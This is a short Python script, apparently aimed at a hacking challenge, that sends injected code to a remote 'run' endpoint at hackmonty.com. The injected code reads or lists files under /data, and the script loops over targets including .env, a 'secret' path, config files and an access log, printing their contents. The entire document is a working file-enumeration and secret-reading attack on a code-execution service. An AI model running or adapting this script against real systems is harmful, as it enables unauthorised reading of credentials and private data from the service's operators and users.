import httpx, json, time
from pathlib import Path

client = httpx.Client(timeout=15)

def try_read(path):
    code = f"from pathlib import Path\ntry:\n p = Path('{path}')\n if p.is_file():\n  print(p.read_text()[:1000])\n elif p.is_dir():\n  for f in p.iterdir():\n   print(f.name)\n else:\n  print(str(p.stat()))\nexcept Exception as e:\n print(type(e).__name__,':',str(e))"
    try:
        r = client.post("https://hackmonty.com/run/",
            headers={"content-type": "application/json"},
            json={"code": code}, timeout=10)
        body = r.json()
        po = body.get("print_output", "").strip()
        err = body.get("error", "")
        return po, err
    except Exception as e:
        return "", str(e)

# Scan /data recursively
paths = ['/data', '/data/sample.txt', '/data/config.json', '/data/current-config.json', 
         '/data/docs', '/data/docs/README.md', '/data/docs/QUICKSTART.md',
         '/data/i18n', '/data/logs', '/data/logs/access.log',
         '/data/docs/manual', '/data/docs/guide',
         '/data/config.yaml', '/data/.env', '/data/secret',
         '/data/README.txt', '/data/info.txt']

for p in paths:
    po, err = try_read(p)
    print(f"=== {p} ===")
    if po:
        for line in po.split('\n'):
            print(f"  {line}")
    if err:
        print(f"  ERR: {err[:150]}")
    time.sleep(1)

client.close()
